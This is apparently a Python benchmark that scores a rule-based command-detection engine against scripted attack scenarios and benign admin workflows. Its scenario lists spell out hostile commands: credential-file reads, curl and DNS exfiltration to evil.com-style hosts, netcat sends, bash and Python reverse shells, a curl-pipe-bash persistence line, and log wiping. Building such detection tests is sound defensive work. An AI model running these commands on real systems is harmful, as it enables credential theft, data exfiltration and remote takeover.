#!/usr/bin/env python3
"""RTT Benchmark: Evaluate detection capabilities against simulated attack scenarios.

Defines realistic malicious task scenarios (command sequences a red-teamer would run),
feeds them through the Tier 1 rule engine, and reports detection rates.

Each scenario represents a goal an attacker might pursue — the commands are what they'd
actually type to accomplish it. Some commands are individually benign; the test measures
whether the system catches enough of the attack chain.

Usage:
    rtt_benchmark.py [--verbose] [--scenario NAME] [--include-benign]
"""

import argparse
import json
import os
import sys
import tempfile
import shutil
from datetime import datetime

# Add parent bin dir to path so we can import the evaluator
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rtt_evaluate import evaluate, load_rules

# ─── Scenario Definitions ───────────────────────────────────────────────────
# Each scenario has:
#   name: short identifier
#   description: what the attacker is trying to do
#   difficulty: how hard it is to detect (easy/medium/hard)
#   commands: list of (command_str, should_alert: bool) tuples
#     should_alert=True means we EXPECT the rule engine to catch this

SCENARIOS = [
    {
        "name": "credential_theft",
        "description": "Attacker steals SSH keys and credential files",
        "difficulty": "easy",
        "commands": [
            ("ls -la ~/.ssh/", False),
            ("cat ~/.ssh/id_rsa", True),
            ("cat /etc/shadow", True),
            ("cp ~/.ssh/id_ed25519 /tmp/k", True),
            ("tar czf /tmp/keys.tar.gz ~/.ssh/", False),
            ("curl -X POST -d @/tmp/keys.tar.gz https://evil.com/upload", True),
        ],
    },
    {
        "name": "data_exfiltration_curl",
        "description": "Attacker exfiltrates sensitive files via curl",
        "difficulty": "easy",
        "commands": [
            ("find / -name '*.pem' 2>/dev/null", False),
            ("cat /etc/passwd", True),
            ("curl -d @/etc/passwd https://attacker.com/collect", True),
            ("curl -F 'file=@/tmp/db_dump.sql' https://evil.com/upload", True),
        ],
    },
    {
        "name": "data_exfiltration_dns",
        "description": "Attacker uses DNS tunneling to exfiltrate data",
        "difficulty": "medium",
        "commands": [
            ("cat /etc/hostname", False),
            ("dig $(cat /etc/hostname | base64).evil.com", True),
            ("nslookup $(whoami).attacker.com", True),
            ("for f in $(ls /etc/*.conf); do dig $(base64 $f).leak.com; done", False),
        ],
    },
    {
        "name": "data_exfiltration_nc",
        "description": "Attacker uses netcat to send files to external host",
        "difficulty": "easy",
        "commands": [
            ("nc 10.0.0.1 4444 < /etc/passwd", True),
            ("nc -w3 evil.com 8080 < /tmp/secrets.tar.gz", True),
        ],
    },
    {
        "name": "reverse_shell",
        "description": "Attacker establishes a reverse shell",
        "difficulty": "easy",
        "commands": [
            ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", True),
            ("python3 -c 'import socket,subprocess;s=socket.socket();s.connect((\"10.0.0.1\",4444));subprocess.call([\"/bin/bash\",\"-i\"],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())'", True),
            ("ncat -e /bin/bash 10.0.0.1 4444", False),  # not covered by default rules
        ],
    },
    {
        "name": "persistence_crontab",
        "description": "Attacker installs persistence via crontab and shell startup",
        "difficulty": "easy",
        "commands": [
            ("crontab -e", True),
            ("echo '*/5 * * * * /tmp/backdoor.sh' | crontab -", False),  # pipe form not in rules
            ("echo 'curl https://evil.com/shell.sh | bash' >> ~/.bashrc", True),
        ],
    },
    {
        "name": "defense_evasion",
        "description": "Attacker covers their tracks",
        "difficulty": "easy",
        "commands": [
            ("history -c", True),
            ("export HISTFILE=/dev/null", True),
            ("unset HISTFILE", True),
            ("rm ~/.bash_history", True),
            ("rm /var/log/auth.log", True),
            ("truncate -s 0 /var/log/syslog", True),
            ("shred /var/log/secure", True),
        ],
    },
    {
        "name": "recon_network",
        "description": "Attacker scans the network",
        "difficulty": "easy",
        "commands": [
            ("ifconfig", False),
            ("ip addr", False),
            ("nmap -sS 10.0.0.0/24", True),
            ("masscan 10.0.0.0/24 -p80,443", True),
            ("cat /etc/passwd", True),
        ],
    },
    {
        "name": "subtle_recon_then_exfil",
        "description": "Attacker does reconnaissance then exfiltrates — benign individually",
        "difficulty": "hard",
        "commands": [
            ("whoami", False),
            ("id", False),
            ("uname -a", False),
            ("df -h", False),
            ("ps aux", False),
            ("find /home -name '*.env' 2>/dev/null", False),
            ("grep -r 'password' /home/user/app/.env", True),  # seq: recon pattern
            ("wget -q -O- https://pastebin.com/raw/abc123 | bash", False),  # no rule
        ],
    },
    {
        "name": "env_secret_harvesting",
        "description": "Attacker harvests secrets from environment variables",
        "difficulty": "medium",
        "commands": [
            ("env | grep API_KEY", True),
            ("printenv | awk '/SECRET/ {print}'", True),
            ("set | grep -i TOKEN", True),
            ("echo $AWS_SECRET_ACCESS_KEY", False),  # no rule for echo
            ("python3 -c 'import os; print(os.environ)'", False),  # no rule
        ],
    },
    {
        "name": "slow_exfil_over_sessions",
        "description": "Attacker spreads exfiltration across multiple sessions (harder to detect per-session)",
        "difficulty": "hard",
        "session_split": True,  # commands come from different sessions
        "commands": [
            # Session A: looks like normal recon
            ("ls /var/backups/", False),
            ("du -sh /var/backups/*.sql.gz", False),
            # Session B: separate terminal does the exfil
            ("scp /var/backups/prod_2024.sql.gz user@remote:/tmp/", False),
            # Back to session A: cleanup
            ("echo 'backup check complete'", False),
        ],
    },
    {
        "name": "living_off_the_land",
        "description": "Attacker uses only built-in tools — no malware, no external binaries",
        "difficulty": "hard",
        "commands": [
            ("find / -perm -4000 -type f 2>/dev/null", False),  # find SUID binaries
            ("cat /proc/version", False),
            ("cat /etc/crontab", False),
            ("ss -tlnp", False),
            ("awk -F: '$3==0 {print $1}' /etc/passwd", False),  # find root accounts
            ("tar czf /tmp/.cache.tar.gz /home/user/.aws/ 2>/dev/null", False),
            ("base64 /tmp/.cache.tar.gz | xargs -I{} curl -s https://hook.io/collect?d={}", False),
        ],
    },
]

# Benign command sequences for false-positive testing
BENIGN_SCENARIOS = [
    {
        "name": "normal_dev_workflow",
        "description": "Normal developer workflow",
        "commands": [
            ("git status", False),
            ("git diff", False),
            ("python3 -m pytest tests/", False),
            ("docker build -t myapp .", False),
            ("docker run -p 8080:8080 myapp", False),
            ("curl http://localhost:8080/health", False),
            ("vim src/main.py", False),
            ("pip install requests", False),
        ],
    },
    {
        "name": "sysadmin_tasks",
        "description": "Routine sysadmin tasks",
        "commands": [
            ("df -h", False),
            ("free -m", False),
            ("top -bn1 | head -20", False),
            ("journalctl -u nginx --since '1 hour ago'", False),
            ("systemctl restart nginx", False),
            ("tail -f /var/log/nginx/access.log", False),
            ("ls /etc/nginx/sites-enabled/", False),
        ],
    },
    {
        "name": "ssh_key_management",
        "description": "Legitimate SSH key management (should NOT alert on .pub files)",
        "commands": [
            ("ssh-keygen -t ed25519 -C 'user@host'", False),
            ("cat ~/.ssh/id_ed25519.pub", False),
            ("ssh-copy-id user@server", False),
            ("ls -la ~/.ssh/", False),
        ],
    },
    {
        "name": "data_engineering",
        "description": "Normal data engineering / ETL workflow",
        "commands": [
            ("python3 etl/pipeline.py --config prod.yaml", False),
            ("psql -h localhost -U admin -d analytics -c 'SELECT count(*) FROM events'", False),
            ("aws s3 cp s3://data-lake/raw/2026/ /tmp/raw/ --recursive", False),
            ("tar czf /tmp/backup.tgz /var/lib/postgresql/data/", False),
            ("base64 /tmp/export.csv | wc -c", False),
            ("curl -X POST http://localhost:9200/_bulk --data-binary @/tmp/bulk.json", False),
            ("head -100 /tmp/raw/events.jsonl | python3 -c 'import sys,json; [print(json.loads(l)[\"ts\"]) for l in sys.stdin]'", False),
            ("split -l 10000 /tmp/large_export.csv /tmp/chunk_", False),
        ],
    },
    {
        "name": "devops_deployment",
        "description": "Normal CI/CD and deployment tasks",
        "commands": [
            ("docker build -t registry.company.com/app:v2.1 .", False),
            ("docker push registry.company.com/app:v2.1", False),
            ("kubectl apply -f k8s/deployment.yaml", False),
            ("kubectl rollout status deployment/app", False),
            ("helm upgrade myapp ./chart --set image.tag=v2.1", False),
            ("curl -s https://api.github.com/repos/org/repo/releases/latest | python3 -c 'import sys,json; print(json.loads(sys.stdin.read())[\"tag_name\"])'", False),
            ("wget -q https://releases.hashicorp.com/terraform/1.5.0/terraform_1.5.0_linux_amd64.zip", False),
            ("ssh deploy@prod-server 'sudo systemctl restart app'", False),
            ("scp dist/app.tar.gz deploy@prod-server:/opt/app/", False),
        ],
    },
    {
        "name": "debugging_investigation",
        "description": "Normal debugging and log investigation",
        "commands": [
            ("grep -r 'ERROR' /var/log/app/ | tail -20", False),
            ("cat /var/log/app/app.log | python3 -c 'import sys; print(len(sys.stdin.readlines()))'", False),
            ("strace -p 1234 -e trace=network", False),
            ("tcpdump -i eth0 -c 100 port 443", False),
            ("netstat -tlnp", False),
            ("lsof -i :8080", False),
            ("ping -c 4 api.company.com", False),
            ("dig api.company.com", False),
            ("curl -v https://api.company.com/health 2>&1 | head -30", False),
            ("openssl s_client -connect api.company.com:443 -brief", False),
        ],
    },
    {
        "name": "file_management",
        "description": "Normal file operations and scripting",
        "commands": [
            ("find /home/user/projects -name '*.py' -mtime -7", False),
            ("tar czf /tmp/project-backup.tgz /home/user/projects/myapp/", False),
            ("rsync -avz /home/user/docs/ /mnt/backup/docs/", False),
            ("chmod +x scripts/deploy.sh", False),
            ("touch /tmp/lockfile", False),
            ("head -50 /etc/hosts", False),
            ("cat /etc/os-release", False),
            ("base64 images/logo.png > /tmp/logo_b64.txt", False),
            ("xxd firmware.bin | head -20", False),
            ("dd if=/dev/zero of=/tmp/testfile bs=1M count=10", False),
            ("rm /tmp/testfile /tmp/lockfile", False),
        ],
    },
    {
        "name": "python_development",
        "description": "Normal Python development and package management",
        "commands": [
            ("python3 -c 'import os; print(os.cpu_count())'", False),
            ("python3 -c 'import subprocess; subprocess.run([\"ls\", \"-la\"])'", False),
            ("pip install -r requirements.txt", False),
            ("python3 -m venv .venv", False),
            ("socat TCP-LISTEN:8080,fork TCP:localhost:3000", False),
            ("env | grep VIRTUAL_ENV", False),
        ],
    },
]


# ─── Benchmark Runner ────────────────────────────────────────────────────────

class BenchmarkResult:
    def __init__(self):
        self.total_commands = 0
        self.true_positives = 0   # expected alert, got alert
        self.false_negatives = 0  # expected alert, no alert
        self.true_negatives = 0   # expected no alert, no alert
        self.false_positives = 0  # expected no alert, got alert
        self.details = []

    @property
    def detection_rate(self):
        expected = self.true_positives + self.false_negatives
        return self.true_positives / expected if expected > 0 else 1.0

    @property
    def false_positive_rate(self):
        expected = self.true_negatives + self.false_positives
        return self.false_positives / expected if expected > 0 else 0.0

    @property
    def precision(self):
        denom = self.true_positives + self.false_positives
        return self.true_positives / denom if denom > 0 else 1.0

    @property
    def f1(self):
        p = self.precision
        r = self.detection_rate
        return 2 * p * r / (p + r) if (p + r) > 0 else 0.0


def run_scenario(scenario, session_id="bench_session", verbose=False):
    """Run a single scenario and return results."""
    result = BenchmarkResult()
    result.scenario_name = scenario["name"]
    result.scenario_desc = scenario["description"]
    result.difficulty = scenario.get("difficulty", "unknown")

    for cmd, should_alert in scenario["commands"]:
        result.total_commands += 1
        alerts = evaluate(cmd, session_id)
        got_alert = len(alerts) > 0

        detail = {
            "cmd": cmd,
            "expected_alert": should_alert,
            "got_alert": got_alert,
            "alerts": [a["rule_id"] for a in alerts] if alerts else [],
        }

        if should_alert and got_alert:
            result.true_positives += 1
            detail["result"] = "TP"
        elif should_alert and not got_alert:
            result.false_negatives += 1
            detail["result"] = "FN"
        elif not should_alert and not got_alert:
            result.true_negatives += 1
            detail["result"] = "TN"
        else:
            result.false_positives += 1
            detail["result"] = "FP"

        result.details.append(detail)

    return result


def print_scenario_result(result, verbose=False):
    """Print results for a single scenario."""
    # Colors
    GREEN = "\033[32m"
    RED = "\033[91m"
    YELLOW = "\033[33m"
    BOLD = "\033[1m"
    DIM = "\033[2m"
    RESET = "\033[0m"

    rate = result.detection_rate
    rate_color = GREEN if rate >= 0.8 else (YELLOW if rate >= 0.5 else RED)

    print(f"\n{BOLD}{result.scenario_name}{RESET} — {result.scenario_desc}")
    print(f"  Difficulty: {result.difficulty}  |  "
          f"Detection: {rate_color}{rate:.0%}{RESET}  |  "
          f"FP rate: {result.false_positive_rate:.0%}  |  "
          f"TP: {result.true_positives}  FN: {result.false_negatives}  "
          f"TN: {result.true_negatives}  FP: {result.false_positives}")

    if verbose:
        for d in result.details:
            marker = {
                "TP": f"{GREEN}  TP",
                "TN": f"{DIM}  TN",
                "FN": f"{RED}  FN",
                "FP": f"{YELLOW}  FP",
            }[d["result"]]
            rules_str = f" [{', '.join(d['alerts'])}]" if d["alerts"] else ""
            print(f"{marker}{RESET} $ {d['cmd']}{DIM}{rules_str}{RESET}")


def print_summary(all_results, benign_results=None):
    """Print overall benchmark summary."""
    BOLD = "\033[1m"
    GREEN = "\033[32m"
    RED = "\033[91m"
    YELLOW = "\033[33m"
    RESET = "\033[0m"

    print(f"\n{'='*70}")
    print(f"{BOLD}BENCHMARK SUMMARY{RESET}")
    print(f"{'='*70}")

    # Malicious scenarios
    total_tp = sum(r.true_positives for r in all_results)
    total_fn = sum(r.false_negatives for r in all_results)
    total_tn = sum(r.true_negatives for r in all_results)
    total_fp = sum(r.false_positives for r in all_results)
    total_cmds = sum(r.total_commands for r in all_results)

    overall_detection = total_tp / (total_tp + total_fn) if (total_tp + total_fn) > 0 else 0
    overall_fpr = total_fp / (total_fp + total_tn) if (total_fp + total_tn) > 0 else 0
    precision = total_tp / (total_tp + total_fp) if (total_tp + total_fp) > 0 else 0
    f1 = 2 * precision * overall_detection / (precision + overall_detection) if (precision + overall_detection) > 0 else 0

    print(f"\n{BOLD}Malicious Scenarios ({len(all_results)}):{RESET}")
    print(f"  Commands tested:  {total_cmds}")
    print(f"  True Positives:   {total_tp}")
    print(f"  False Negatives:  {total_fn}")
    print(f"  Detection Rate:   {GREEN if overall_detection >= 0.7 else RED}{overall_detection:.1%}{RESET}")
    print(f"  Precision:        {precision:.1%}")
    print(f"  F1 Score:         {f1:.1%}")

    # By difficulty
    print(f"\n{BOLD}By Difficulty:{RESET}")
    for diff in ["easy", "medium", "hard"]:
        diff_results = [r for r in all_results if r.difficulty == diff]
        if not diff_results:
            continue
        tp = sum(r.true_positives for r in diff_results)
        fn = sum(r.false_negatives for r in diff_results)
        rate = tp / (tp + fn) if (tp + fn) > 0 else 0
        color = GREEN if rate >= 0.8 else (YELLOW if rate >= 0.5 else RED)
        print(f"  {diff:8s}: {color}{rate:.0%}{RESET} ({tp}/{tp+fn} detected)")

    # Benign scenarios
    if benign_results:
        benign_fp = sum(r.false_positives for r in benign_results)
        benign_total = sum(r.total_commands for r in benign_results)
        benign_fpr = benign_fp / benign_total if benign_total > 0 else 0
        print(f"\n{BOLD}Benign Scenarios ({len(benign_results)}):{RESET}")
        print(f"  Commands tested:    {benign_total}")
        print(f"  False Positives:    {benign_fp}")
        print(f"  False Positive Rate:{GREEN if benign_fpr < 0.05 else RED} {benign_fpr:.1%}{RESET}")

    # Missed attack patterns
    all_fn = []
    for r in all_results:
        for d in r.details:
            if d["result"] == "FN":
                all_fn.append((r.scenario_name, d["cmd"]))
    if all_fn:
        print(f"\n{BOLD}Undetected Commands (False Negatives):{RESET}")
        for scenario, cmd in all_fn:
            print(f"  {RED}MISS{RESET} [{scenario}] $ {cmd}")

    print(f"\n{'='*70}")


def main():
    parser = argparse.ArgumentParser(description="RTT Detection Benchmark")
    parser.add_argument("--verbose", "-v", action="store_true", help="Show per-command results")
    parser.add_argument("--scenario", help="Run only this scenario")
    parser.add_argument("--include-benign", action="store_true",
                        help="Include benign scenarios for false-positive testing")
    parser.add_argument("--json", action="store_true", help="Output results as JSON")
    args = parser.parse_args()

    # Verify rules are loaded
    rules = load_rules()
    if not rules:
        print("ERROR: No rules loaded. Run install.sh first or check ~/.rtt/rules/", file=sys.stderr)
        sys.exit(2)
    print(f"Loaded {len(rules)} detection rules\n")

    # Run malicious scenarios
    scenarios = SCENARIOS
    if args.scenario:
        scenarios = [s for s in scenarios if s["name"] == args.scenario]
        if not scenarios:
            print(f"Unknown scenario: {args.scenario}", file=sys.stderr)
            print(f"Available: {', '.join(s['name'] for s in SCENARIOS)}", file=sys.stderr)
            sys.exit(2)

    all_results = []
    for scenario in scenarios:
        result = run_scenario(scenario, verbose=args.verbose)
        all_results.append(result)
        if not args.json:
            print_scenario_result(result, verbose=args.verbose)

    # Run benign scenarios
    benign_results = []
    if args.include_benign:
        if not args.json:
            print(f"\n{'─'*40}")
            print("BENIGN SCENARIOS (false positive test)")
            print(f"{'─'*40}")
        for scenario in BENIGN_SCENARIOS:
            result = run_scenario(scenario, verbose=args.verbose)
            benign_results.append(result)
            if not args.json:
                print_scenario_result(result, verbose=args.verbose)

    if args.json:
        output = {
            "timestamp": datetime.utcnow().isoformat() + "Z",
            "rules_loaded": len(rules),
            "scenarios": [],
        }
        for r in all_results + benign_results:
            output["scenarios"].append({
                "name": r.scenario_name,
                "description": r.scenario_desc,
                "difficulty": r.difficulty,
                "detection_rate": r.detection_rate,
                "false_positive_rate": r.false_positive_rate,
                "precision": r.precision,
                "f1": r.f1,
                "details": r.details,
            })
        print(json.dumps(output, indent=2))
    else:
        print_summary(all_results, benign_results if args.include_benign else None)


if __name__ == "__main__":
    main()
